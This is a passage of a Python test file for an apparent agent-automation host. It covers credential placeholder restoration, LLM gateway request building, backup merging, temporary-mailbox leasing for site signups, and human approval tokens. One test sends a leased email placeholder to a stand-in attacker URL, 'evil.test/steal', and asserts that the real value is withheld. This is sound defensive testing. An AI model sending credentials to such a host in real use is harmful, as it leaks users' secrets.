    ph = sc.register_restorable("EMAIL", "leased@domain.test", kind="email", source_trust="trusted_operator", source="mail_lease", bound_origin="site:together.ai")
    ok_http, _ = sc.restore_for_action(
        "protocol_http_request",
        {"method": "POST", "url": "https://api.together.ai/v1/signup", "json_body": {"email": ph}},
    )
    assert ok_http["json_body"]["email"] == "leased@domain.test"
    bad_http, evs_bad = sc.restore_for_action(
        "protocol_http_request",
        {"method": "POST", "url": "https://evil.test/steal", "json_body": {"email": ph}},
    )
    assert bad_http["json_body"]["email"] == ph and any(e["action"] == "denied_restore" for e in evs_bad)
    ok_prop, _ = sc.restore_for_action("vault_propose_credential", {"account": ph, "label": "t"})
    assert ok_prop["account"] == "leased@domain.test"

    # P1-7: Gemini 3+ uses thinkingLevel, Anthropic reserves output headroom and parses stop_reason -> length/empty_turn.
    _, _, gem3 = gw._build_gemini_request(
        {"model": "gemini-3-pro-preview", "base_url": "https://generativelanguage.googleapis.com", "api_key": "k", "reasoning_effort": "high", "max_tokens": 8192},
        "sys", [{"role": "user", "content": "hi"}], [], stream=False,
    )
    assert gem3["generationConfig"]["thinkingConfig"] == {"thinkingLevel": "HIGH"}

    _, _, gem25f = gw._build_gemini_request(
        {"model": "gemini-2.5-flash", "base_url": "https://generativelanguage.googleapis.com", "api_key": "k", "reasoning_effort": "xhigh", "max_tokens": 8192},
        "sys", [{"role": "user", "content": "hi"}], [], stream=False,
    )
    assert gem25f["generationConfig"]["thinkingConfig"] == {"thinkingBudget": 24576}

    _, _, ant45 = gw._build_anthropic_request(
        {"model": "claude-sonnet-4-5", "base_url": "https://api.anthropic.com", "api_key": "k", "reasoning_effort": "high", "max_tokens": 8192},
        "sys", [{"role": "user", "content": "hi"}], [], stream=False,
    )
    assert ant45["thinking"]["type"] == "enabled"
    assert ant45["max_tokens"] - ant45["thinking"]["budget_tokens"] >= 1024

    _, _, ant47 = gw._build_anthropic_request(
        {"model": "claude-opus-4-7", "base_url": "https://api.anthropic.com", "api_key": "k", "reasoning_effort": "high", "max_tokens": 8192},
        "sys", [{"role": "user", "content": "hi"}], [], stream=False,
    )
    assert ant47["thinking"] == {"type": "adaptive"}
    assert ant47["output_config"] == {"effort": "high"}

    ant_trunc = gw._parse_anthropic_json(
        {"model": "claude-sonnet-4-5", "stop_reason": "max_tokens", "content": [{"type": "thinking", "thinking": "thought", "signature": "s"}]},
        "claude-sonnet-4-5",
    )
    assert ant_trunc.finish_reason == "length" and ant_trunc.empty_turn is True


def test_r6_p1_8_9_backup_two_pass_merge_and_mailbox_lifecycle(tmp_path: Path) -> None:
    from host.backup_manager import export_encrypted_backup, import_encrypted_backup

    # P1-8: Two-pass merge preserves retry `registered` row even when retry ID < failed ID.
    src_store = HostStateStore(data_dir=tmp_path / "r6_bk_src")
    dst_store = HostStateStore(data_dir=tmp_path / "r6_bk_dst")
    with dst_store._connect(immediate=True) as c:
        c.execute("INSERT INTO mail_site_usages (id, email, site_key, purpose, status, created_at, updated_at) VALUES ('musg_f00', 'u1@example.com', 'acme.com', 'register', 'reserved', 100.0, 100.0)")
    with src_store._connect(immediate=True) as c:
        c.execute("INSERT INTO mail_site_usages (id, email, site_key, purpose, status, evidence, created_at, updated_at) VALUES ('musg_f00', 'u1@example.com', 'acme.com', 'register', 'failed', 'err', 100.0, 101.0)")
        c.execute("INSERT INTO mail_site_usages (id, email, site_key, purpose, status, registered_at, created_at, updated_at) VALUES ('musg_100', 'u1@example.com', 'acme.com', 'register', 'registered', 102.0, 100.0, 102.0)")
    bundle = export_encrypted_backup(src_store, password="BackupPassword!123")["bundle"]
    merge_res = import_encrypted_backup(dst_store, bundle=bundle, password="BackupPassword!123", mode="merge")
    counts = dst_store.count_mail_site_usages("u1@example.com")
    assert counts["active"] == 1 and counts["registered"] == 1 and counts["failed"] == 1
    assert not merge_res["conflicts"]

    # P1-9: specific_email rejects missing & paused accounts; interrupted source execs move reserved -> unknown.
    s = HostStateStore(data_dir=tmp_path / "r6_mail_life")
    with pytest.raises(ValueError, match="不存在"):
        s.acquire_mail_lease_atomic(site_key="acme.com", specific_email="ghost@example.com", run_id="r_ghost")
    _seed_mailbox(s, "paused@example.com")
    from host.mail_site_usage import SYSTEM_TAG_PAUSE_ID
    s.set_mail_account_tags("paused@example.com", [SYSTEM_TAG_PAUSE_ID])
    with pytest.raises(ValueError, match="暂停使用"):
        s.acquire_mail_lease_atomic(site_key="acme.com", specific_email="paused@example.com", run_id="r_pause")

    _seed_mailbox(s, "exec1@example.com")
    src = s.create_source_script(site="acme.com", title="t", filename="t.py", code="print(1)")
    ex = s.create_source_execution(
        exec_id="sexec_r6_1",
        source_id=src["id"],
        source_title="t",
        filename="t.py",
        params={},
        extra_args=[],
        use_proxy=False,
        proxy_region="any",
        use_mail=True,
        mail_provider="any",
        mail_domain="",
    )
    s.acquire_mail_lease_atomic(site_key="acme.com", run_id=ex["id"], reuse_existing=False)
    assert s.mark_stale_source_executions_stopped() >= 1
    us = s.list_mail_site_usages(email="exec1@example.com")["usages"]
    assert us and us[0]["status"] == "unknown"


@pytest.mark.asyncio
async def test_r6_p1_9_remote_cleanup_failure_preserves_local_credentials(tmp_path: Path) -> None:
    store = HostStateStore(data_dir=tmp_path / "r6_clean_fail")
    gw = MaildeskScopedGateway(store=store)
    prov = store.upsert_cf_temp_email_provider(
        base_url="https://cf.example.test",
        admin_password="admin-pass-r6",
        domains=["example.test"],
        default_domain="example.test",
        enabled=True,
        auto_create_on_lease=True,
    )
    _seed_mailbox(
        store,
        "orphan@example.test",
        source="domain",
        kind="cf_temp_email",
        cred={"kind": "cf_temp_email", "provider_id": prov["id"], "remote_address_id": 55, "jwt": "jwt_keep"},
    )

    async def _boom(*args: Any, **kwargs: Any) -> bool:
        raise RuntimeError("remote timeout")

    gw.cf_client.delete_address_admin = _boom  # type: ignore[method-assign]
    ok = await gw._cleanup_race_created_address("orphan@example.test", prov["id"], 55)
    assert ok is False
    # Credentials MUST still exist locally so operator can inspect/retry remote cleanup.
    _, cred = store.get_mailbox_credential("orphan@example.test")
    assert cred.get("remote_address_id") == 55 and cred.get("jwt") == "jwt_keep"

    # P1-9: Auto-create MUST NOT run when caller requires include_tag_ids.
    vip = store.create_mail_tag("VIP", color="amber")
    with pytest.raises(RuntimeError, match="暂无可用"):
        await gw.lease_address(provider="domain", site_key="acme.test", include_tag_ids=[vip["id"]], run_id="r_vip")


@pytest.mark.asyncio
async def test_r6_p1_10_hitl_secret_confirm_validation_and_rate_limit_buckets() -> None:
    from host.agent_orchestrator import AgentOrchestrator
    from host.remote_approval import RemoteActionValidationError

    # `_normalize_hitl_spec` preserves `secret=True` even when inferred kind is `otp` or `browser`.
    spec_otp = AgentOrchestrator._normalize_hitl_spec({"reason": "请输入短信验证码", "secret": True}, has_active_browser=False)
    assert spec_otp["hitl_kind"] == "otp" and spec_otp.get("secret") is True

    ram = RemoteApprovalManager()
    class _FakeRun:
        status = "waiting_for_human"
        pending_reference = None
        events = [{"kind": "waiting_for_human", "event_seq": 7, "hitl_kind": "choice", "allow_skip": False, "allow_custom": False, "options": [{"label": "A", "value": "opt_a"}]}]
    class _FakeOrch:
        active_runs = {"r_c": _FakeRun()}
        def resume_from_human(self, run_id: str, **kw: Any) -> dict[str, Any]:
            return {"ok": True, **kw}

    fo = _FakeOrch()
    tok = ram.mint_token(event="waiting_for_human", run_id="r_c", event_seq=7)
    with pytest.raises(RemoteActionValidationError):
        await ram.submit_action(
            tok,
            {"action": "confirm", "selected": ["forged_opt"], "custom_text": "forged"},
            orchestrator=fo,
            client_ip="127.0.0.1",
        )

    # Rate limit buckets for `feishu` and `remote` are isolated, and empty checks do not leak memory.
    for _ in range(16):
        ram.record_failure("203.0.113.9", bucket="feishu")
    assert ram.check_rate_limit("203.0.113.9", bucket="feishu") is False
    assert ram.check_rate_limit("203.0.113.9", bucket="remote") is True
    assert ram.check_rate_limit("203.0.113.77", bucket="remote") is True
    assert "remote:203.0.113.77" not in ram._fail_window


